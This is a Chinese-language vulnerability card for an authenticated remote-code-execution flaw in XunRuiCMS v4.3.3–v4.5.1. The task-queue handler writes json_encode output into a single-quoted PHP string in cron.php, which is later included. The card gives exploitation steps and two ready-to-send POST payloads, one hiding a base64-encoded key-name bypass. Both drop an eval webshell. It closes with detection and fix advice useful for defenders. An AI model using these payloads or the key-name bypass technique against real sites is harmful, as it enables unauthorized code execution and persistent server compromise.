---
id: web-php-rce-xunruicms-cron-config-write-include-rce
title: 迅睿CMS v4.3.3-v4.5.1 后台任务队列写入 cron.php 配置致 RCE：json_encode 不转义单引号闭合字符串
type: scenario
domain: web
path: web/php/rce
technique: xunruicms-cron-config-write-include-rce
aliases:
- 迅睿CMS Cron 代码注入
- XunRuiCMS cron.php RCE
- Cms Cron add 任意代码注入
- WRITEPATH config/cron.php
- dr_safe_filename 数组 key 绕过
- 迅睿CMS 后台 getshell
tags:
- php
- xunruicms
- cms
- rce
- code-injection
- config-write
- json-encode
- file-inclusion
- webshell
cve: []
severity: high
confidence: high
status: verified
affected_versions: v4.3.3 - v4.5.1
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V817
  verified_at: '2026-11-15T14:16:31+08:00'
  notes: 已对照原文与全部38张截图核对：v4.3.3-4.5.0 与 v4.5.1 两段 add() 代码、WRITEPATH 默认 cache/、json_encode 不转义单引号、v4.5.1 dr_safe_filename 只洗值不洗数组键、两段 POST payload（含 csrf 与 base64 片段）与写入后 cron.php 内容(img12/15)逐项一致；版本区间按原文 v4.3.3到v4.5.1 已设 affected_versions=v4.3.3 - v4.5.1（核对通过）。说明：图片清单无 04-06/38，文中未引用，不影响。dedup 除自比对均 related/new，dup-scan 无涉及 pair。未实际复跑 PoC
---

## 一句话结论

迅睿CMS（XunRuiCMS）v4.3.3 到 v4.5.1 的后台「应用 → 任务队列」`Cron::add()` 把用户 POST 数据用 `json_encode` 后拼进单引号包裹的 PHP 字符串，写入 `WRITEPATH.'config/cron.php'`；由于 `json_encode` 不转义单引号，值或数组键中的 `'` 可闭合字符串并注入任意 PHP 代码，而该文件在每次调用 add() 时被 `require` 包含，访问一次即可执行注入代码（如落 webshell）。

## 原理

- `add()` 逻辑：若 `WRITEPATH.'config/cron.php'` 存在则先 `require`；随后把 `$_POST['data']` 经 xss 清洗后 `file_put_contents` 写入：
  `<?php defined('FCPATH') OR exit('No direct script access allowed');\n $json='<json_encode($post)>';`
  可控内容就落在 `$json` 的单引号字符串里。`WRITEPATH` 默认是站点根目录下 `cache/`（可在 index.php 配置），即该 PHP 文件位于 Web 根内。
- 关键点：PHP 的 `json_encode` 只转义双引号，**不转义单引号**。攻击者输入中的 `'` 会原样写入文件，从而提前闭合 `$json='...'`，其后的文本成为 PHP 代码；由于该文件会被 require 包含，注入代码在包含时执行。`add()` 是先 require 再写文件，因此写入后的下一次访问（如再次请求 add 页面）触发执行。
- v4.3.3-4.5.0：值字段 `data[1][code]` 无专门过滤，直接放 `[';file_put_contents(...);return;']` 即可；xss 清洗会把 `<` 等编码，可用 `htmlspecialchars_decode` 与 `base64_decode('KA==')`（`(`）、`base64_decode('Ig==')`（`"`）、`base64_decode('KQ==')`（`)`）在运行时还原载荷。`return;` 用于结束执行，使文件剩余部分作为合法字符串继续解析。
- v4.5.1：写入前对每个 `$post` 条目的 `name`/`code` 值做 `dr_safe_filename()` 清洗（删除 `..`、`/`、`\`、空格、`<`、`>`、`{`、`}`、`;`、`:`、`[`、`]`、`'`、`"`、`*`、`?`），但**数组键（含多维键）完全不过滤**。把恶意载荷放进键名（如 `data[1][code":"1"}}';eval(base64_decode(...));return;']=1`），json_encode 转义键中的双引号、不转义单引号，同样闭合字符串执行。
- 版本差异只影响注入点位置（值 vs 键），不影响「写入单引号 PHP 字符串 → 被 require 执行」的本质。触发权限为管理员或拥有「应用 → 任务队列」管理权限的账号，需要携带有效的 `csrf_test_name`。

## 触发条件

- 迅睿CMS 版本在 v4.3.3 ~ v4.5.1。
- 攻击者已登录后台，且为管理员或具备「应用 → 任务队列」管理权限。
- 能获取后台表单的 `csrf_test_name`（访问 `/Admin.php?c=Cron&m=add` 抓保存请求即可）。
- 站点目录可写（`cache/config/cron.php` 由 Web 进程写入，默认如此）。

## 利用步骤

1. 登录后台，访问 `/Admin.php?c=Cron&m=add`，抓点击「保存」的 POST 包，取出 `csrf_test_name`。
2. 按版本构造注入请求：
   - v4.3.3-4.5.0：把载荷放入 `data[1][code]`（保留 `data[1][name]=` 空值即可）。
   - v4.5.1：把载荷放入数组键 `data[1][code":"1"}}';eval(...);return;']=1`，并把 `data[1][name]` 设为非空（否则该条目会被 unset）。
3. 发送 POST（`isform=1` + csrf token + data），响应 `{"code":1,"msg":"操作成功"}`，此时 `cache/config/cron.php` 已被写入恶意内容。
4. 再次访问 `/Admin.php?c=Cron&m=add`，`add()` 开头的 `require` 执行注入代码，例如在同目录写 `webshell.php`。
5. 访问生成的 `webshell.php` 并连接（如蚁剑，密码为载荷中的 `password`），确认执行；清理时删除 cron.php 与 webshell。

## PoC

v4.3.3-4.5.0（POST body，URL 编码前）：

```text
isform=1&csrf_test_name=<TOKEN>&data[1][name]=&data[1][code]=[';file_put_contents('webshell.php',htmlspecialchars_decode('<').'?php eval'.base64_decode('KA==').'@$_POST['.base64_decode('Ig==').'password'.base64_decode('Ig==').']'.base64_decode('KQ==').';?'.htmlspecialchars_decode('>'));return;']
```

v4.5.1（键名注入）：

```text
isform=1&csrf_test_name=<TOKEN>&data[1][name]=1&data[1][code":"1"}}';eval(base64_decode('ZmlsZV9wdXRfY29udGVudHMoJ3dlYnNoZWxsLnBocCcsJzw/cGhwIGV2YWwoQCRfUE9TVFsicGFzc3dvcmQiXSk7Pz4nKTtyZXR1cm47'));return;']=1
```

两版写出的 `cache/config/cron.php` 形如：

```php
<?php defined('FCPATH') OR exit('No direct script access allowed');
 $json='{"1":{"name":"","code":"[';file_put_contents('webshell.php',htmlspecialchars_decode('&lt;')...);return;']"}}';
```

再次访问 `/Admin.php?c=Cron&m=add` 后生成内容为 `<?php eval(@$_POST["password"]);?>` 的 webshell。文档在 v4.5.0 与 v4.5.1 源码、截图下验证；未在本机复跑。

## 变体与关联

- 同类「后台把可控数据写入 PHP 配置文件」的注入见 [[web-php-taocms-config-write-safeword-quote-escape-getshell]]（taocms 设置写 config.php 的单引号转义缺陷）与 [[web-php-rce-install-config-unescaped-dbname]]（安装向导写 config.php 未转义库名）；本卡是迅睿 Cron 的 `json_encode` 单引号缺口 + require 包含，注入点与版本差异（值/键）不同。
- v4.5.1 的键名绕过思路可迁移：凡「只过滤值不过滤键」的入库前过滤，都可尝试把载荷放键名（PHP 数组键、JSON 键、multipart 字段名等）。
- 关联 [[web-php-deserialization-xunruicms-qrcode-getimagesize-phar-ci4-system]]（同 CMS 另一面）。

## 检测与防御

- 修复：写入前对键和值统一做白名单（仅允许字母数字下划线），或改用 `var_export`/`json_encode` 后以 `<?php return ...;` 形式写入并禁止用户控制字符串边界；不要让配置文件位于 Web 可访问目录。
- 检测：监控 `cache/config/cron.php` 的新增/修改与内容中的 `file_put_contents`、`eval`、`base64_decode`；审计「任务队列」保存请求里的单引号、双引号、`;`、`(` 等异常字符（尤其出现在参数名/键名中）。
- 加固：后台最小权限，任务队列权限只授予可信管理员；上传/缓存目录禁止脚本执行；定期比对 cron.php 基线。
